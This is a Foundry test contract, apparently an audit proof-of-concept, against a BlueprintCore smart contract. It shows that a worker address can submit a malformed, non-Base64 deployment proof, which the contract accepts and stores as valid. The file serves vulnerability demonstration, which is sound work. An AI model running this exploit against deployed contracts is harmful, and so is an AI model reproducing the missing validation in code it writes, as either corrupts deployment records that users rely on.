// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../src/BlueprintCore.sol";

contract Exploit_196_L00_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(workerAddress);

        // Normal user creates project and deployment request
        bytes32 requestID = blueprint.createProjectIDAndDeploymentRequest(
            projectId,
            "base64Proposal",
            "https://example.com"
        );

        // Worker claims the deployment request
        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(projectId, requestID);

        // Worker submits malformed Base64 proof
        string memory malformedProof = "!!!!not-base64";
        vm.prank(workerAddress);
        blueprint.submitProofOfDeployment(projectId, requestID, malformedProof);

        // Assert malformed proof was accepted and stored
        (BlueprintCore.Status status, ) = blueprint.requestDeploymentStatus(requestID);
        assertEq(uint256(status), uint256(BlueprintCore.Status.GeneratedProof), "status not GeneratedProof");
        assertEq(blueprint.getDeploymentProof(requestID), malformedProof, "malformed proof not stored");
    }
}
